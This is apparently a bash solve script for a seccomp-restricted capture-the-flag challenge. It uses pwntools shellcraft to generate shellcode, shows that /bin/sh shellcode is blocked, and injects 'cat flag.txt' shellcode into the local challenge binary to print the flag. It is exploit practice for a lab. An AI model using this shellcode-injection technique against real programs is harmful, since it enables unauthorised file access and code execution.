#!/usr/bin/env bash
# 18 seccomp ORW from a Kali terminal: pwntools' shellcraft CLI makes raw shellcode (give it </dev/null, it
# reads stdin otherwise). /bin/sh dies with SIGSYS (exit 159 = 128 + 31); 'cat' (open + sendfile) + exit passes.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=18; cd ../public/$N
shellcraft -f raw amd64.linux.sh </dev/null > /tmp/sh.bin
./chall < /tmp/sh.bin > /dev/null 2>&1 && rc=0 || rc=$?; echo "[*] /bin/sh shellcode: exit code $rc"
{ shellcraft -f raw amd64.linux.cat flag.txt; shellcraft -f raw amd64.linux.exit 0; } </dev/null > /tmp/cat.bin
echo "[*] cat + exit shellcode: $(stat -c %s /tmp/cat.bin) bytes"
./chall < /tmp/cat.bin | tee /tmp/o$N; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
